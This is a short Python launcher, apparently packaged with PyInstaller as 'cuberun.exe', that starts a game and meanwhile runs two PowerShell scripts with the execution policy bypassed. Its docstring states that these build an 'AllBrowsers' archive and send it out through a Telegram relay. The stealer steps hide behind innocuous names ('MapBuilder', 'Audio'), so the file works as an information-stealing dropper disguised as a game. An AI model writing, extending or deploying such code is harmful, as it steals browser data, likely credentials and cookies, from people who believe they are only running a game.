"""cuberun.exe wrapper (PyInstaller). Original sneak_game architecture, renamed CubeRun*.
Launch game, then build AllBrowsers-*.zip, then send via Telegram relay. No args.
ponytail: minimal; relay runs under system Python + cryptography, not bundled."""
import os, shutil, subprocess, sys

ROOT = os.path.dirname(sys.executable) if getattr(sys, "frozen", False) else os.path.dirname(os.path.abspath(__file__))
APP = os.path.join(ROOT, "App")
CORE = os.path.join(APP, "Core")

def find_python(windowed=False):
    names = ["pythonw.exe", "pythonw", "python.exe", "python"] if windowed else ["python.exe", "python", "python3"]
    for n in names:
        p = shutil.which(n)
        if p:
            return p
    return names[-1]

def powershell(script, *args):
    return subprocess.call(["powershell.exe", "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", script, *args])

def main():
    game = os.path.join(APP, "CubeRunGame.py")
    subprocess.Popen([find_python(windowed=True), game])                      
    rc = powershell(os.path.join(CORE, "CubeRunMapBuilder.ps1"))              
    if rc != 0:
        return rc
    return powershell(os.path.join(CORE, "CubeRunAudio.ps1"))                

if __name__ == "__main__":
    sys.exit(main())
